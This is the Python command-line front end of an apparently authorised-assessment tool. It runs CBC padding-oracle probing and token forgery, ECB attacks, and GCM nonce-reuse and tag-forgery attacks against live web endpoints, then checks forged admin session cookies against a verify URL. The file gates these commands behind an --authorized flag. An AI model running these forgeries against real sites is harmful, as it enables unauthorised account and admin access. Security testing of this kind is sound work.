import argparse
import base64
import binascii
import json
import sys
from pathlib import Path
from urllib.error import HTTPError, URLError
from urllib.parse import urlsplit
from urllib.request import Request, urlopen

from modecrypt.attacks.base import AttackResult
from modecrypt.attacks.cbc.http_oracle import (
    HttpOracleConfig,
    HttpPaddingOracle,
    OracleRequestError,
)
from modecrypt.attacks.cbc.oracle_detector import detect_padding_oracle
from modecrypt.attacks.cbc.padding_oracle import PaddingOracleAttack
from modecrypt.attacks.ecb import cli as ecb_cli
from modecrypt.attacks.gcm import runner as gcm_runner
from modecrypt.attacks.gcm.gcm import GcmMessage
from modecrypt.attacks.gcm.http_oracle import (
    GcmOracleConfig,
    GcmRequestError,
    HttpGcmOracle,
)
from modecrypt.core.assessment import assess

ITEMS = {"session-token": "Session token"}
TOKEN_ENCODINGS = ("base64", "base64url", "hex", "raw")
CBC_TOKEN_ENCODING = "base64"


def website_url(value: str) -> str:
    if any(character.isspace() or ord(character) < 32 for character in value):
        raise argparse.ArgumentTypeError(
            "website URL must not contain whitespace or control characters"
        )

    try:
        parsed = urlsplit(value)
        port = parsed.port
    except ValueError as error:
        raise argparse.ArgumentTypeError("invalid website URL") from error

    if parsed.scheme not in {"http", "https"} or not parsed.hostname or port == 0:
        raise argparse.ArgumentTypeError("enter a website URL beginning with http:// or https://")
    if parsed.username is not None or parsed.password is not None:
        raise argparse.ArgumentTypeError("website URL must not contain credentials")
    return value


def read_evidence(path: Path) -> dict[str, object]:
    evidence = json.loads(path.read_text(encoding="utf-8"))
    if not isinstance(evidence, dict):
        raise TypeError("the evidence file must contain a JSON object")
    return evidence


def decode_token(value: str, encoding: str) -> bytes:
    """Decode the token copied from the target into the bytes sent on the wire."""
    value = value.strip()
    try:
        if encoding == "base64":
            return base64.b64decode(value, validate=True)
        if encoding == "base64url":
            padded = value + "=" * (-len(value) % 4)
            return base64.urlsafe_b64decode(padded)
        if encoding == "hex":
            return bytes.fromhex(value)
        return value.encode("latin-1")
    except (ValueError, binascii.Error) as error:
        raise ValueError(f"token is not valid {encoding}") from error


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(prog="modecrypt")
    commands = parser.add_subparsers(required=True, dest="command")

    assess_parser = commands.add_parser("assess", help="review session-token evidence")
    assess_parser.add_argument("website", type=website_url)
    assess_parser.add_argument("--item", choices=ITEMS, default="session-token")
    assess_parser.add_argument("--evidence", type=Path, help="path to a local JSON evidence file")

    cbc_parser = commands.add_parser("cbc", help="CBC-mode checks for authorized targets")
    cbc_commands = cbc_parser.add_subparsers(required=True, dest="cbc_command")
    probe_parser = cbc_commands.add_parser(
        "probe",
        help="check whether an endpoint leaks distinguishable padding errors",
    )
    probe_parser.add_argument("config", type=Path, help="path to the oracle JSON config")
    token_source = probe_parser.add_mutually_exclusive_group(required=True)
    token_source.add_argument("--token", help="token copied from the target")
    token_source.add_argument(
        "--token-file",
        type=Path,
        help="read the token from a file instead of the command line",
    )
    probe_parser.add_argument(
        "--token-encoding",
        choices=TOKEN_ENCODINGS,
        default=CBC_TOKEN_ENCODING,
        help="encoding used by the copied token",
    )
    probe_parser.add_argument("--attempts", type=int, default=3)
    probe_parser.add_argument("--item", choices=ITEMS, default="session-token")
    probe_parser.add_argument("--website", help="website label for the report")
    probe_parser.add_argument(
        "--authorized",
        action="store_true",
        help="confirm you have permission to test the configured endpoint",
    )

    forge_parser = cbc_commands.add_parser(
        "forge",
        help="encrypt a chosen payload with CBC-R and optionally verify it",
    )
    forge_parser.add_argument("config", type=Path, help="path to the oracle JSON config")
    payload_source = forge_parser.add_mutually_exclusive_group(required=True)
    payload_source.add_argument(
        "--payload",
        help='plaintext to encrypt, for example \'{"admin":1}\'',
    )
    payload_source.add_argument(
        "--payload-file",
        type=Path,
        help="read the plaintext payload from a file",
    )
    forge_parser.add_argument("--workers", type=int, default=8)
    forge_parser.add_argument("--objective", default="Gain admin-only access")
    forge_parser.add_argument("--item", choices=ITEMS, default="session-token")
    forge_parser.add_argument("--website", help="website label for the report")
    forge_parser.add_argument(
        "--verify-url",
        help="URL to request with the forged token in a cookie",
    )
    forge_parser.add_argument(
        "--cookie-name",
        default="vault_session",
        help="cookie name used with --verify-url",
    )
    forge_parser.add_argument("--verify-status", type=int, default=200)
    forge_parser.add_argument(
        "--verify-marker",
        help="text that must appear in the verify response",
    )
    forge_parser.add_argument("--report", type=Path, help="write a JSON report file")
    forge_parser.add_argument(
        "--authorized",
        action="store_true",
        help="confirm you have permission to test the configured endpoint",
    )

    attack_parser = commands.add_parser(
        "attack", help="run an attack: attack <mode> <technique>"
    )
    attack_modes = attack_parser.add_subparsers(dest="mode", metavar="<mode>")
    ecb_cli.add_ecb_commands(attack_modes)
    attack_parser.set_defaults(_node_help=attack_parser.print_help)
    ecb_cli.add_ecb_commands(commands)

    gcm_parser = commands.add_parser("gcm", help="GCM-mode checks for authorized targets")
    gcm_commands = gcm_parser.add_subparsers(required=True, dest="gcm_command")

    gcm_sample = gcm_commands.add_parser(
        "sample", help="fetch samples from the configured sample_url"
    )
    gcm_sample.add_argument("config", type=Path, help="path to the GCM oracle JSON config")
    gcm_sample.add_argument(
        "--msg",
        action="append",
        help="message to encrypt (repeat for several samples)",
    )
    gcm_sample.add_argument("--count", type=int, default=1)
    gcm_sample.add_argument("--authorized", action="store_true")

    gcm_auth = gcm_commands.add_parser(
        "auth", help="check whether the endpoint really verifies GCM tags"
    )
    gcm_auth.add_argument("config", type=Path, help="path to the GCM oracle JSON config")
    gcm_auth.add_argument("--samples", type=Path, required=True, help="JSON samples file")
    gcm_auth.add_argument("--index", type=int, default=0, help="which sample to use")
    gcm_auth.add_argument("--report", type=Path, help="write a JSON report file")
    gcm_auth.add_argument("--authorized", action="store_true")

    gcm_nonce = gcm_commands.add_parser(
        "nonce-reuse", help="detect nonce reuse and recover plaintext"
    )
    gcm_nonce.add_argument("config", type=Path)
    gcm_nonce.add_argument("--samples", type=Path, required=True)
    gcm_nonce.add_argument("--known-index", type=int, help="sample with a known plaintext")
    gcm_nonce.add_argument("--known-plaintext", help="known plaintext as text")
    gcm_nonce.add_argument("--known-plaintext-hex", help="known plaintext as hex")
    gcm_nonce.add_argument("--report", type=Path)
    gcm_nonce.add_argument("--authorized", action="store_true")

    gcm_forge = gcm_commands.add_parser(
        "forge", help="recover the GHASH key and forge a valid tag"
    )
    gcm_forge.add_argument("config", type=Path)
    gcm_forge.add_argument("--samples", type=Path, required=True)
    gcm_forge.add_argument("--payload", help='chosen plaintext, for example \'{"admin":1}\'')
    gcm_forge.add_argument("--known-index", type=int, help="sample with a known plaintext")
    gcm_forge.add_argument("--known-plaintext", help="known plaintext as text")
    gcm_forge.add_argument("--known-plaintext-hex", help="known plaintext as hex")
    gcm_forge.add_argument("--verify-url", help="URL to request with the forged cookie")
    gcm_forge.add_argument("--cookie-name", default="gcm_session")
    gcm_forge.add_argument("--verify-marker", help="text that must appear in the verify response")
    gcm_forge.add_argument("--verify-status", type=int, default=200)
    gcm_forge.add_argument("--report", type=Path)
    gcm_forge.add_argument("--authorized", action="store_true")

    raw = list(sys.argv[1:] if argv is None else argv)
    args = parser.parse_args(ecb_cli.normalize_argv(raw))

    if args.command in {"attack", "ecb"}:
        return ecb_cli.dispatch(parser, args)

    if args.command == "assess":
        return _run_assess(assess_parser, args)

    if args.command == "gcm":
        if not args.authorized:
            gcm_parser.error(
                "--authorized is required; only test endpoints you own or have written permission to assess"
            )
        if args.gcm_command == "sample":
            return _run_gcm_sample(args)
        if args.gcm_command == "auth":
            return _run_gcm_auth(gcm_auth, args)
        if args.gcm_command == "nonce-reuse":
            return _run_gcm_nonce_reuse(gcm_nonce, args)
        return _run_gcm_forge(gcm_forge, args)

    if args.cbc_command == "probe":
        if not args.authorized:
            probe_parser.error(
                "--authorized is required; only test endpoints you own or have written permission to assess"
            )
        return _run_cbc_probe(probe_parser, args)

    if not args.authorized:
        forge_parser.error(
            "--authorized is required; only test endpoints you own or have written permission to assess"
        )
    return _run_cbc_forge(forge_parser, args)


def _run_assess(parser: argparse.ArgumentParser, args: argparse.Namespace) -> int:
    try:
        evidence = read_evidence(args.evidence) if args.evidence else {}
        result = assess(evidence)
    except (OSError, ValueError, TypeError) as error:
        parser.error(str(error))

    print(f"Website    {args.website}")
    print(f"Item       {ITEMS[args.item]}")
    print(f"Mode       {result.mode or 'Unknown'}")
    source = "Supplied evidence" if result.mode else "No mode supplied"
    print(f"Evidence   {source}")
    for finding in result.findings:
        print(f"{finding.status:<10} {finding.label}")
    print(f"Result     {result.status}")
    return 0


def _run_cbc_probe(parser: argparse.ArgumentParser, args: argparse.Namespace) -> int:
    try:
        config = HttpOracleConfig.from_json_file(args.config)
        token_text = (
            args.token
            if args.token is not None
            else args.token_file.read_text(encoding="utf-8")
        )
        token = decode_token(token_text, args.token_encoding)
        oracle = HttpPaddingOracle(config, authorized=args.authorized)
        detection = detect_padding_oracle(oracle.observe, token, attempts=args.attempts)
    except (OSError, ValueError, TypeError) as error:
        parser.error(str(error))
    except OracleRequestError as error:
        print(f"Error      {error}")
        return 1

    endpoint = urlsplit(config.url)
    website = args.website or f"{endpoint.scheme}://{endpoint.netloc}"
    print(f"Website    {website}")
    print(f"Item       {ITEMS[args.item]}")
    print("Mode       CBC")
    print("Objective  Detect distinguishable padding errors")
    print(f"Probes     {detection.probes}")
    print(f"Verdict    {detection.verdict}")
    for observation in detection.evidence:
        print(f"Evidence   {observation}")
    return 0


def _run_cbc_forge(parser: argparse.ArgumentParser, args: argparse.Namespace) -> int:
    try:
        config = HttpOracleConfig.from_json_file(args.config)
        payload_text = (
            args.payload
            if args.payload is not None
            else args.payload_file.read_text(encoding="utf-8").strip()
        )
        if not payload_text:
            raise ValueError("payload must not be empty")

        oracle = HttpPaddingOracle(config, authorized=args.authorized)
        attack = PaddingOracleAttack(oracle, workers=args.workers, delay=0.0)
        forged = attack.encrypt_token(payload_text.encode("utf-8"), pad=True)
        oracle_status, oracle_body = oracle.fetch(forged)
    except (OSError, ValueError, TypeError) as error:
        parser.error(str(error))
    except OracleRequestError as error:
        print(f"Error      {error}")
        return 1

    evidence = [
        f"forged {len(forged)}-byte token from a {len(payload_text)}-byte payload",
        f"oracle endpoint returned HTTP {oracle_status}",
    ]
    oracle_text = oracle_body.decode("utf-8", errors="replace")
    if oracle_text:
        evidence.append(f"oracle response: {oracle_text[:300]}")

    verify_status: int | None = None
    verified: bool | None = None
    if args.verify_url:
        try:
            verify_status, verify_body = _http_get_with_cookie(
                args.verify_url,
                args.cookie_name,
                forged.hex(),
                timeout=config.timeout,
            )
        except (OSError, ValueError) as error:
            parser.error(str(error))

        verify_text = verify_body.decode("utf-8", errors="replace")
        marker_ok = args.verify_marker is None or args.verify_marker in verify_text
        verified = verify_status == args.verify_status and marker_ok
        evidence.append(f"verify URL returned HTTP {verify_status}")
        evidence.append(f"verify marker {'found' if marker_ok else 'not found'}")
        if verify_text:
            evidence.append(f"verify response: {verify_text[:300]}")
    elif oracle_status == 200:
        verified = True
    elif oracle_status == 403:
        verified = False

    if verified is True:
        result_status = "SUCCESS"
    elif verified is False:
        result_status = "FAILED"
    else:
        result_status = "UNVERIFIED"

    result = AttackResult(
        mode="CBC",
        objective=args.objective,
        status=result_status,
        evidence=tuple(evidence),
    )

    endpoint = urlsplit(config.url)
    website = args.website or f"{endpoint.scheme}://{endpoint.netloc}"
    print(f"Website    {website}")
    print(f"Item       {ITEMS[args.item]}")
    print("Mode       CBC")
    print(f"Objective  {args.objective}")
    print(f"Payload    {payload_text}")
    print(f"Workers    {args.workers}")
    print(f"Probes     {attack.probes}")
    print(f"Oracle     HTTP {oracle_status}")
    print(f"Forged     {forged.hex()}")
    if verify_status is not None:
        print(f"Verify     HTTP {verify_status}")
    for observation in result.evidence:
        print(f"Evidence   {observation}")
    print(f"Result     {result.status}")

    if args.report:
        report = {
            "website": website,
            "item": ITEMS[args.item],
            "mode": "CBC",
            "objective": args.objective,
            "payload": payload_text,
            "forged_token": forged.hex(),
            "observed_evidence": list(result.evidence),
            "outcome": result.status,
        }
        try:
            args.report.parent.mkdir(parents=True, exist_ok=True)
            args.report.write_text(
                json.dumps(report, indent=2) + "\n",
                encoding="utf-8",
            )
        except OSError as error:
            parser.error(str(error))

    return 0 if result.status == "SUCCESS" else 1


def _gcm_oracle(args: argparse.Namespace) -> HttpGcmOracle:
    config = GcmOracleConfig.from_json_file(args.config)
    return HttpGcmOracle(config, authorized=args.authorized)


def _known_plaintext(
    parser: argparse.ArgumentParser, args: argparse.Namespace
) -> tuple[int, bytes] | None:
    if args.known_index is None:
        if args.known_plaintext or args.known_plaintext_hex:
            parser.error("--known-index is required with a known plaintext")
        return None
    if args.known_plaintext_hex is not None:
        return args.known_index, gcm_runner.decode_known_plaintext(
            args.known_plaintext_hex, "hex"
        )
    if args.known_plaintext is None:
        parser.error("provide --known-plaintext or --known-plaintext-hex")
    return args.known_index, gcm_runner.decode_known_plaintext(args.known_plaintext)


def _print_gcm(result: gcm_runner.GcmRunResult) -> None:
    print(f"Website    {result.website}")
    print("Item       GCM session token")
    print("Mode       GCM")
    print(f"Objective  {result.objective}")
    if result.probes:
        print(f"Probes     {result.probes}")
    for line in result.evidence:
        print(f"Evidence   {line}")
    print(f"Outcome    {result.outcome}")


def _write_gcm_report(path: Path, result: gcm_runner.GcmRunResult) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(result.report(), indent=2) + "\n", encoding="utf-8")


def _run_gcm_sample(args: argparse.Namespace) -> int:
    try:
        oracle = _gcm_oracle(args)
        messages = args.msg or ["user=guest"]
        samples = [
            oracle.fetch_sample(message)
            for message in messages
            for _ in range(max(1, args.count))
        ]
    except (OSError, ValueError, TypeError, GcmRequestError) as error:
        print(f"Error      {error}")
        return 1

    from modecrypt.attacks.gcm.gcm import encode_token

    encoding = oracle.config.encoding
    payload = {
        "encoding": encoding,
        "samples": [
            {
                "nonce": encode_token(sample.nonce, encoding),
                "ciphertext": encode_token(sample.ciphertext, encoding),
                "tag": encode_token(sample.tag, encoding),
                "aad": encode_token(sample.aad, encoding) if sample.aad else "",
            }
            for sample in samples
        ],
    }
    print(json.dumps(payload, indent=2))
    return 0


def _run_gcm_auth(
    parser: argparse.ArgumentParser, args: argparse.Namespace
) -> int:
    try:
        oracle = _gcm_oracle(args)
        samples, _ = gcm_runner.load_samples(args.samples, oracle.config.encoding)
        if not 0 <= args.index < len(samples):
            parser.error("--index is out of range")
        result = gcm_runner.run_auth(oracle, samples[args.index])
    except (OSError, ValueError, TypeError, GcmRequestError) as error:
        print(f"Error      {error}")
        return 1

    _print_gcm(result)
    if args.report:
        _write_gcm_report(args.report, result)
    return 0 if result.outcome == "SUCCESS" else 1


def _run_gcm_nonce_reuse(
    parser: argparse.ArgumentParser, args: argparse.Namespace
) -> int:
    known = _known_plaintext(parser, args)
    try:
        oracle = _gcm_oracle(args)
        samples, _ = gcm_runner.load_samples(args.samples, oracle.config.encoding)
        result = gcm_runner.run_nonce_reuse(
            samples,
            known_plaintexts={known[0]: known[1]} if known else None,
            website=gcm_runner.website_of(oracle),
        )
    except (OSError, ValueError, TypeError) as error:
        print(f"Error      {error}")
        return 1

    _print_gcm(result)
    if args.report:
        _write_gcm_report(args.report, result)
    return 0 if result.outcome == "SUCCESS" else 1


def _run_gcm_forge(
    parser: argparse.ArgumentParser, args: argparse.Namespace
) -> int:
    known = _known_plaintext(parser, args)
    try:
        oracle = _gcm_oracle(args)
        samples, _ = gcm_runner.load_samples(args.samples, oracle.config.encoding)
        if len(samples) < 2:
            parser.error("forge needs at least two samples with the same nonce")
        result = gcm_runner.run_forge(
            oracle,
            samples[0],
            samples[1],
            payload=args.payload.encode("utf-8") if args.payload else None,
            known_plaintext=known[1] if known else None,
            verify_url=args.verify_url,
            cookie_name=args.cookie_name,
            verify_marker=args.verify_marker,
            verify_status=args.verify_status,
        )
    except (OSError, ValueError, TypeError, GcmRequestError) as error:
        print(f"Error      {error}")
        return 1

    _print_gcm(result)
    if args.report:
        _write_gcm_report(args.report, result)
    return 0 if result.outcome == "SUCCESS" else 1


def _http_get_with_cookie(
    url: str,
    cookie_name: str,
    token_hex: str,
    *,
    timeout: float,
) -> tuple[int, bytes]:
    request = Request(
        url,
        headers={
            "Cookie": f"{cookie_name}={token_hex}",
            "User-Agent": "ModeCrypt/0.1 (authorized assessment)",
        },
        method="GET",
    )
    try:
        with urlopen(request, timeout=timeout) as response:
            return response.status, response.read()
    except HTTPError as error:
        return error.code, error.read()
    except URLError as error:
        raise OSError(f"verify request failed: {error.reason}") from error
